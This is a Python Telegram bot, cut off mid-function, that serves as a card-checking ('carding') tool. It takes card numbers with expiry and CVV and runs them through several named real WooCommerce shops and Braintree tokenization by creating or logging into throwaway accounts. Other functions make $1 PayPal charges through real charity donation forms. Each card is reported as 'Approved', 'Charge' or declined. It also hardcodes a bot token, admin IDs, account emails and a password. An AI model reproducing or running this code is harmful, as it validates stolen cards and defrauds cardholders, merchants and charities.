import os, sys, json, time, re, random, string, base64, threading
import telebot
import requests
from telebot import types
from bs4 import BeautifulSoup
from datetime import datetime, timedelta
from user_agent import generate_user_agent
from re import findall
from requests_toolbelt.multipart.encoder import MultipartEncoder

# ========== إنشاء الملفات المطلوبة تلقائياً ==========
def create_initial_files():
    if not os.path.exists('data.json'):
        with open('data.json', 'w') as f:
            f.write('{"8361356314": {"timer": "2099-12-31 23:59", "plan": "VIP Subscribed"}}')
    
    if not os.path.exists('cok.txt'):
        with open('cok.txt', 'w') as f:
            f.write('kbjeata@hi2.in')
    
    if not os.path.exists('combo.txt'):
        with open('combo.txt', 'w') as f:
            f.write('')

create_initial_files()

# ========== الإعدادات العامة ==========
TOKEN = '8310896162:AAHMBARii385Z5o3Ck4kcL4_CH9sCTpHkX4'
bot = telebot.TeleBot(TOKEN, parse_mode="HTML")

ADMIN_ID = '8361356314'
ADMINS = ['8361356314']
MY_ID = ['8361356314']
HITS_GROUP = '@brokchk'

# ========== المتغيرات العامة ==========
acc = None
stopuser = {}
command_usage = {}
MAX_LINES = 1000

# حالات البوابات
check_enabled_br1 = True
check_enabled_br2 = True
check_enabled_br3 = True
check_enabled_br4 = True
check_enabled_ch1 = True
check_enabled_ppc = True  # بوابة PayPal Charge الجديدة

# ========== وظائف توليد الحسابات ==========
def generate_random_account():
    global acc
    name = ''.join(random.choices(string.ascii_lowercase, k=20))
    number = ''.join(random.choices(string.digits, k=4))
    acc = f"{name}{number}@gmail.com"
    return acc

def generate_emails_periodically():
    while True:
        generate_random_account()
        time.sleep(0.1)

# تشغيل توليد الحسابات في thread منفصل
threading.Thread(target=generate_emails_periodically, daemon=True).start()

# ========== دوال الفحص الرئيسية ==========
def Tele(ccx):
    try:
        ccx = ccx.strip()
        parts = re.split(r'[ |/]', ccx)
        c = parts[0]
        mm = parts[1]
        ex = parts[2]
        cvc = parts[3]
        
        try:
            yy = ex[2] + ex[3]
            if '2' in ex[3] or '1' in ex[3]:
                yy = ex[2] + '7'
        except:
            yy = ex[0] + ex[1]
            if '2' in ex[1] or '1' in ex[1]:
                yy = ex[0] + '7'
        
        user = generate_user_agent()
        r = requests.Session()
        username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        email = f"{username}@gmail.com"
        
        headers = {'User-Agent': user}
        
        # إنشاء حساب
        json_data = {'email': email, 'password': email}
        response = r.post('https://shop.trifectanutrition.com/wp-json/tf/v1/fb/user/create/email',
                         headers=headers, json=json_data)
        
        # الحصول على العنوان
        addadres = r.get('https://shop.trifectanutrition.com/my-account/edit-address/billing/', 
                        cookies=r.cookies, headers=headers)
        address = re.search(r'name="woocommerce-edit-address-nonce" value="(.*?)"', addadres.text).group(1)
        
        # تحديث العنوان
        data = {
            'billing_first_name': 'Hussein',
            'billing_last_name': 'Alfuraijii',
            'billing_company': '',
            'billing_country': 'CA',
            'billing_address_1': '3480 Granada Ave',
            'billing_city': 'Los Angeles',
            'billing_state': 'AB',
            'billing_postcode': 'T7S 1E8',
            'billing_phone': '3153153152',
            'billing_email': email,
            'save_address': 'Save address',
            'woocommerce-edit-address-nonce': address,
            '_wp_http_referer': '/my-account/edit-address/billing/',
            'action': 'edit_address',
        }
        r.post('https://shop.trifectanutrition.com/my-account/edit-address/billing/', 
               headers=headers, data=data)
        
        # الحصول على nonce
        rrr = r.get("https://shop.trifectanutrition.com/my-account/add-payment-method/", headers=headers)
        nonce = findall(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', rrr.text)[0]
        client = re.search(r'client_token_nonce":"([^"]+)"', rrr.text).group(1)
        
        # الحصول على token
        data = {'action': 'wc_braintree_credit_card_get_client_token', 'nonce': client}
        response = r.post('https://shop.trifectanutrition.com/wordpress/wp-admin/admin-ajax.php',
                         headers=headers, data=data)
        
        enc = response.json()['data']
        dec = base64.b64decode(enc).decode('utf-8')
        auth = re.findall(r'"authorizationFingerprint":"(.*?)"', dec)[0]
        
        # Tokenize البطاقة
        headers_braintree = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }
        
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': 'ae0e96cd-7aa2-418c-8fba-6627701d117c'},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }',
            'variables': {
                'input': {
                    'creditCard': {'number': c, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response = requests.post('https://payments.braintree-api.com/graphql', 
                                headers=headers_braintree, json=json_data)
        tok = response.json()['data']['tokenizeCreditCard']['token']
        
        # إضافة طريقة الدفع
        data = {
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': 'master-card',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '',
            'wc-braintree-credit-card-3d-secure-order-total': '0.00',
            'wc_braintree_credit_card_payment_nonce': tok,
            'wc_braintree_device_data': '',
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = r.post('https://shop.trifectanutrition.com/my-account/add-payment-method/', 
                         headers=headers, data=data)
        text = response.text
        
        # تحليل النتيجة
        pattern = r'Reason: (.+?)\s*</li>'
        match = re.search(pattern, text)
        
        if match:
            result = match.group(1)
        else:
            if 'added' in text or 'Payment method successfully added.' in text:
                return "Approved ✅"
            else:
                try:
                    result = text.split('Status code ')[1].split('<')[0]
                except:
                    result = 'Unknow Response'
        
        # تصنيف النتائج
        if 'risk_threshold' in result:
            return "RISK: Retry this BIN later."
        elif 'You cannot add a new payment method so soon after the previous one' in result:
            return "Please wait for 20 seconds."
        elif 'Nice! New payment method added' in result or 'Payment method successfully added.' in result:
            return 'Approved ✅'
        elif 'Duplicate card exists in the vault.' in result:
            return 'Approved ✅! - Duplicate'
        elif "avs: Gateway Rejected: avs" in result or "avs_and_cvv: Gateway Rejected: avs_and_cvv" in result or "cvv: Gateway Rejected: cvv" in result:
            return 'Approved ✅! - AVS-CVV'
        elif "Invalid postal code" in result or "CVV." in result:
            return 'Approved ✅! - Invalid postal code and cvv'
        elif "Card Issuer Declined CVV" in result:
            return 'Approved ✅! - Declined CVV'
        elif not re.search(r'[A-Za-z]', result) and not re.search(r'[0-9]', result):
            return 'Approved ✅!'
        else:
            return result
            
    except Exception as e:
        return f"Error: {str(e)}"

def Tele2(ccx):
    try:
        ccx = ccx.strip()
        parts = re.split(r'[ |/]', ccx)
        c = parts[0]
        mm = parts[1]
        ex = parts[2]
        cvc = parts[3]
        
        try:
            yy = ex[2] + ex[3]
            if '2' in ex[3] or '1' in ex[3]:
                yy = ex[2] + '7'
        except:
            yy = ex[0] + ex[1]
            if '2' in ex[1] or '1' in ex[1]:
                yy = ex[0] + '7'
        
        user = generate_user_agent()
        r = requests.Session()
        username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        email = f"{username}@gmail.com"
        
        headers = {'User-Agent': user}
        
        # التسجيل
        rrr = r.get("https://www.ecosmetics.com/my-account/add-payment-method/", headers=headers)
        login = findall(r'name="woocommerce-register-nonce" value="(.*?)"', rrr.text)[0]
        
        data = {
            'email': email,
            'password': email,
            'wc_order_attribution_source_type': 'typein',
            'wc_order_attribution_referrer': '(none)',
            'woocommerce-register-nonce': login,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'register': 'Register',
        }
        
        r.post('https://www.ecosmetics.com/my-account/add-payment-method/', headers=headers, data=data)
        
        # تحديث العنوان
        addadres = r.get('https://www.ecosmetics.com/my-account/edit-address/billing/', cookies=r.cookies, headers=headers)
        address = re.search(r'name="woocommerce-edit-address-nonce" value="(.*?)"', addadres.text).group(1)
        
        data = {
            'billing_first_name': 'Hussein',
            'billing_last_name': 'Alfuraijii',
            'billing_company': '',
            'billing_country': 'US',
            'billing_address_1': '3480 Granada Ave',
            'billing_city': 'Los Angeles',
            'billing_state': 'CA',
            'billing_postcode': '90001',
            'billing_phone': '3153153152',
            'billing_email': email,
            'save_address': 'Save address',
            'woocommerce-edit-address-nonce': address,
            '_wp_http_referer': '/my-account/edit-address/billing/',
            'action': 'edit_address',
        }
        
        r.post('https://www.ecosmetics.com/my-account/edit-address/billing/', headers=headers, data=data)
        
        # الحصول على nonce و auth
        rrr = r.get("https://www.ecosmetics.com/my-account/add-payment-method/", headers=headers)
        nonce = findall(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', rrr.text)[0]
        aut = rrr.text.split(r'var wc_braintree_client_token')[1].split('"')[1]
        base4 = str(base64.b64decode(aut))
        auth = base4.split('"authorizationFingerprint":')[1].split('"')[1]
        
        # Tokenize البطاقة
        headers_braintree = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }
        
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': 'ae0e96cd-7aa2-418c-8fba-6627701d117c'},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }',
            'variables': {
                'input': {
                    'creditCard': {'number': c, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response = requests.post('https://payments.braintree-api.com/graphql', 
                                headers=headers_braintree, json=json_data)
        tok = response.json()['data']['tokenizeCreditCard']['token']
        
        # إضافة طريقة الدفع
        data = {
            'payment_method': 'braintree_cc',
            'braintree_cc_nonce_key': tok,
            'braintree_cc_device_data': '{"device_session_id":"aa402142489e8b963c861d5042544862","fraud_merchant_id":null,"correlation_id":"1d8424a02ce5556a6edb90ee54425d39"}',
            'braintree_cc_3ds_nonce_key': '',
            'woocommerce-add-payment-method-nonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = r.post('https://www.ecosmetics.com/my-account/add-payment-method/', 
                         headers=headers, data=data)
        text = response.text
        
        # تحليل النتيجة
        return analyze_result(text)
        
    except Exception as e:
        return f"Error: {str(e)}"

def Tele3(ccx):
    try:
        ccx = ccx.strip()
        parts = re.split(r'[ |/]', ccx)
        c = parts[0]
        mm = parts[1]
        ex = parts[2]
        cvc = parts[3]
        
        try:
            yy = ex[2] + ex[3]
            if '2' in ex[3] or '1' in ex[3]:
                yy = ex[2] + '7'
        except:
            yy = ex[0] + ex[1]
            if '2' in ex[1] or '1' in ex[1]:
                yy = ex[0] + '7'
        
        user = generate_user_agent()
        r = requests.Session()
        
        # قراءة حسابات من ملف
        accounts = []
        if os.path.exists('cok.txt'):
            with open('cok.txt', 'r') as f:
                accounts = [line.strip() for line in f.readlines() if line.strip()]
        
        if not accounts:
            accounts = ["bmwiraqy9074@gmail.com"]
        
        # اختيار حساب عشوائي
        cookei = random.choice(accounts)
        
        headers = {'User-Agent': user}
        
        # تسجيل الدخول
        rrr = r.get("https://sensorex.com/my-account/add-payment-method/", headers=headers)
        login = findall(r'name="woocommerce-login-nonce" value="(.*?)"', rrr.text)[0]
        
        data = {
            'username': cookei,
            'password': '123bmS1234',
            'woocommerce-login-nonce': login,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'login': 'Log in',
        }
        
        r.post('https://sensorex.com/my-account/add-payment-method/', headers=headers, data=data)
        
        # الحصول على nonce و auth
        rrr = r.get("https://sensorex.com/my-account/add-payment-method/", headers=headers)
        nonce = re.findall(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', rrr.text)[0]
        client = re.search(r'client_token_nonce":"([^"]+)"', rrr.text).group(1)
        
        data = {
            'action': 'wc_braintree_credit_card_get_client_token',
            'nonce': client,
        }
        
        response = r.post('https://sensorex.com/wp-admin/admin-ajax.php', headers=headers, data=data)
        enc = response.json()['data']
        dec = base64.b64decode(enc).decode('utf-8')
        auth = re.findall(r'"authorizationFingerprint":"(.*?)"', dec)[0]
        
        # Tokenize البطاقة
        headers_braintree = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': user,
        }
        
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': '31446d87-50b3-423b-a81f-6762e028d872'},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }',
            'variables': {
                'input': {
                    'creditCard': {'number': c, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response = requests.post('https://payments.braintree-api.com/graphql', 
                                headers=headers_braintree, json=json_data)
        tok = response.json()['data']['tokenizeCreditCard']['token']
        
        # إضافة طريقة الدفع
        data = {
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': 'visa',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '',
            'wc-braintree-credit-card-3d-secure-order-total': '0.00',
            'wc_braintree_credit_card_payment_nonce': tok,
            'wc_braintree_device_data': '',
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = r.post('https://sensorex.com/my-account/add-payment-method/', 
                         headers=headers, data=data)
        
        # تحليل النتيجة باستخدام BeautifulSoup
        soup = BeautifulSoup(response.text, 'html.parser')
        try:
            msg = soup.find('ul', class_='woocommerce-error').text.strip()
        except:
            msg = response.text
        
        return analyze_result(msg)
        
    except Exception as e:
        return f"Error: {str(e)}"

def notauto(ccx):
    try:
        ccx = ccx.strip()
        parts = re.split(r'[ |/]', ccx)
        c = parts[0]
        mm = parts[1]
        ex = parts[2]
        cvc = parts[3]
        
        try:
            yy = ex[2] + ex[3]
            if '2' in ex[3] or '1' in ex[3]:
                yy = ex[2] + '7'
        except:
            yy = ex[0] + ex[1]
            if '2' in ex[1] or '1' in ex[1]:
                yy = ex[0] + '7'
        
        user = generate_user_agent()
        r = requests.Session()
        
        # قائمة الحسابات الاحتياطية
        accounts = """aopzstu@hi2.in
xlwlwbrz@hi2.in
wkadykmy@hi2.in
fxfilzkg@hi2.in
ssyyxs@hi2.in
flyyzy@hi2.in""".split('\n')
        
        # اختيار حساب عشوائي
        cookei = random.choice(accounts)
        
        headers = {'User-Agent': user}
        
        # تسجيل الدخول
        data = {
            'login_username': cookei,
            'login_password': '123bmS1234',
            'login_remember': 'true',
            'login_submit': 'Sign In',
            'login_redirect': 'https://ifeat.org/my-account/',
            'login_form_id': '3',
            'pp_current_url': 'https://ifeat.org/my-account/',
            'login_referrer_page': '',
        }
        
        r.post('https://ifeat.org/my-account/payment-methods/', headers=headers, data=data)
        
        # الحصول على nonce و auth
        rrr = r.get("https://ifeat.org/my-account/add-payment-method/", headers=headers)
        nonce = re.findall(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', rrr.text)[0]
        client = re.search(r'client_token_nonce":"([^"]+)"', rrr.text).group(1)
        
        data = {
            'action': 'wc_braintree_credit_card_get_client_token',
            'nonce': client,
        }
        
        response = r.post('https://ifeat.org/wp-admin/admin-ajax.php', headers=headers, data=data)
        enc = response.json()['data']
        dec = base64.b64decode(enc).decode('utf-8')
        auth = re.findall(r'"authorizationFingerprint":"(.*?)"', dec)[0]
        
        # Tokenize البطاقة
        headers_braintree = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': user,
        }
        
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': '31446d87-50b3-423b-a81f-6762e028d872'},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }',
            'variables': {
                'input': {
                    'creditCard': {'number': c, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response = requests.post('https://payments.braintree-api.com/graphql', 
                                headers=headers_braintree, json=json_data)
        tok = response.json()['data']['tokenizeCreditCard']['token']
        
        # إضافة طريقة الدفع
        data = {
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': 'visa',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '',
            'wc-braintree-credit-card-3d-secure-order-total': '0.00',
            'wc_braintree_credit_card_payment_nonce': tok,
            'wc_braintree_device_data': '',
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = r.post('https://ifeat.org/my-account/add-payment-method/', 
                         headers=headers, data=data)
        text = response.text
        
        return analyze_result(text)
        
    except Exception as e:
        return f"Error: {str(e)}"

def Tele4(ccx):
    try:
        ccx = ccx.strip()
        parts = re.split(r'[ |/]', ccx)
        c = parts[0]
        mm = parts[1]
        ex = parts[2]
        cvc = parts[3]
        
        try:
            yy = ex[2] + ex[3]
            if '2' in ex[3] or '1' in ex[3]:
                yy = ex[2] + '7'
        except:
            yy = ex[0] + ex[1]
            if '2' in ex[1] or '1' in ex[1]:
                yy = ex[0] + '7'
        
        r = requests.Session()
        user = generate_user_agent()
        
        # استخدام الحساب المتولد
        email = acc if acc else "test@gmail.com"
        
        headers = {'User-Agent': user}
        
        # إنشاء حساب
        rr = r.get('https://www.annavasily.com.au/wp-admin/', headers=headers)
        login = findall(r'name="register-security" value="(.*?)"', rr.text)[0]
        
        data = {
            'pt_register_user_email': email,
            'pt_register_user_password': email,
            'pt_subscribe_me': 'on',
            'is_quiz': 'false',
            'action': 'pt_register_member',
            'register-security': login,
            '_wp_http_referer': '/',
        }
        
        r.post('https://www.annavasily.com.au/wp-admin/admin-ajax.php', headers=headers, data=data)
        
        # الحصول على nonce و auth
        rrr = r.get('https://www.annavasily.com.au/my-account/add-payment-method/', headers=headers)
        nonce = findall(r'name="_wpnonce" value="(.*?)"', rrr.text)[0]
        aut = rrr.text.split(r'var wc_braintree_client_token')[1].split('"')[1]
        base4 = str(base64.b64decode(aut))
        auth = base4.split('"authorizationFingerprint":')[1].split('"')[1]
        
        # Tokenize البطاقة
        headers_braintree = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }
        
        json_data = {
            'clientSdkMetadata': {'source': 'client', 'integration': 'dropin2', 'sessionId': 'c7ee5540-3661-4774-862f-47faddc81d09'},
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }',
            'variables': {
                'input': {
                    'creditCard': {'number': c, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc},
                    'options': {'validate': False}
                }
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response = r.post('https://payments.braintree-api.com/graphql', 
                         headers=headers_braintree, json=json_data)
        tok = response.json()['data']['tokenizeCreditCard']['token']
        
        # إضافة طريقة الدفع
        data = {
            'payment_method': 'braintree_cc',
            'braintree_cc_nonce_key': tok,
            'braintree_cc_device_data': '',
            'braintree_cc_3ds_nonce_key': '',
            '_wpnonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = r.post('https://www.annavasily.com.au/my-account/add-payment-method/', 
                         headers=headers, data=data)
        text = response.text
        
        return analyze_result(text, charge_gate=True)
        
    except Exception as e:
        return f"Error: {str(e)}"

def paypal(ccx):
    try:
        ccx = ccx.strip()
        parts = ccx.split("|")
        n = parts[0]
        mm = parts[1]
        yy = parts[2]
        cvc = parts[3].strip()
        
        if "20" in yy:
            yy = yy.split("20")[1]
        
        r = requests.Session()
        user = generate_user_agent()
        
        headers = {'user-agent': user}
        response = r.get('https://angkorhospital.org/donate/cambodia/', cookies=r.cookies, headers=headers)
        
        id_form1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text).group(1)
        id_form2 = re.search(r'name="give-form-id" value="(.*?)"', response.text).group(1)
        nonec = re.search(r'name="give-form-hash" value="(.*?)"', response.text).group(1)
        
        enc = re.search(r'"data-client-token":"(.*?)"', response.text).group(1)
        dec = base64.b64decode(enc).decode('utf-8')
        au = re.search(r'"accessToken":"(.*?)"', dec).group(1)
        
        # إنشاء طلب
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://angkorhospital.org/donate/cambodia/',
            'give-form-url': 'https://angkorhospital.org/donate/cambodia/',
            'give-form-minimum': '1.00',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-amount': '1.00',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        r.post('https://angkorhospital.org/wp-admin/admin-ajax.php', cookies=r.cookies, headers=headers, data=data)
        
        # الحصول على token
        headers_paypal = {
            'authority': 'cors.api.paypal.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-EG;q=0.8,en-US;q=0.7,en;q=0.6',
            'authorization': f'Bearer {au}',
            'braintree-sdk-version': '3.32.0-payments-sdk-dev',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'paypal-client-metadata-id': '7d9928a1f3f1fbc240cfd71a3eefe835',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': user,
        }
        
        json_data = {
            'payment_source': {
                'card': {
                    'number': n,
                    'expiry': f'20{yy}-{mm}',
                    'security_code': cvc,
                    'attributes': {'verification': {'method': 'SCA_WHEN_REQUIRED'}},
                }
            },
            'application_context': {'vault': False},
        }
        
        response = r.post(f'https://cors.api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                         headers=headers_paypal, json=json_data)
        
        text = response.text
        
        if 'true' in text or 'sucsess' in text:
            return "Charge !"
        elif 'DO_NOT_HONOR' in text:
            return "Do not honor"
        elif 'INSUFFICIENT_FUNDS' in text:
            return 'Insufficient Funds'
        elif 'CVV2_FAILURE' in text:
            return "Card Issuer Declined CVV"
        elif 'EXPIRED_CARD' in text:
            return "EXPIRED CARD"
        else:
            try:
                result = response.json()['data']['error']
                return result
            except:
                return "UNKNOWN_ERROR"
                
    except Exception as e:
        return f"Error: {str(e)}"

# ================== PayPal Charge Gateway الجديدة $1 ==================
def paypal_charge_gate(ccx):
    try:
        ccx = ccx.strip()
        n = ccx.split("|")[0]
        mm = ccx.split("|")[1]
        yy = ccx.split("|")[2]
        cvc = ccx.split("|")[3].strip()
        
        if "20" in yy:
            yy = yy.split("20")[1]	
            
        user_agent = generate_user_agent()
        
        headers = {
            'user-agent': user_agent,
        }
        
        r = requests.Session()
        response = r.get('https://www.okfp.org.uk/donate', cookies=r.cookies, headers=headers)
        id_form1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text).group(1)
        id_form2 = re.search(r'name="give-form-id" value="(.*?)"', response.text).group(1)
        nonec = re.search(r'name="give-form-hash" value="(.*?)"', response.text).group(1)
        
        enc = re.search(r'"data-client-token":"(.*?)"',response.text).group(1)
        dec = base64.b64decode(enc).decode('utf-8')
        au = re.search(r'"accessToken":"(.*?)"', dec).group(1)
        
        headers = {
            'origin': 'https://okfp.org.uk',
            'referer': 'https://www.okfp.org.uk/donate',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://www.okfp.org.uk/donate',
            'give-form-url': 'https://www.okfp.org.uk/donate',
            'give-form-minimum': '1.00',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '1.00',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        response = r.post('https://okfp.org.uk/wp-admin/admin-ajax.php', cookies=r.cookies, headers=headers, data=data)
        data_mp = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.okfp.org.uk/donate'),
            'give-form-url': (None, 'https://www.okfp.org.uk/donate'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data_mp.content_type,
            'origin': 'https://okfp.org.uk',
            'referer': 'https://www.okfp.org.uk/donate',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        params = {
            'action': 'give_paypal_commerce_create_order',
        }
        
        response = r.post(
            'https://okfp.org.uk/wp-admin/admin-ajax.php',
            params=params,
            cookies=r.cookies,
            headers=headers,
            data=data_mp
        )
        tok = (response.json()['data']['id'])
        
        headers = {
            'authority': 'cors.api.paypal.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-EG;q=0.8,en-US;q=0.7,en;q=0.6',
            'authorization': f'Bearer {au}',
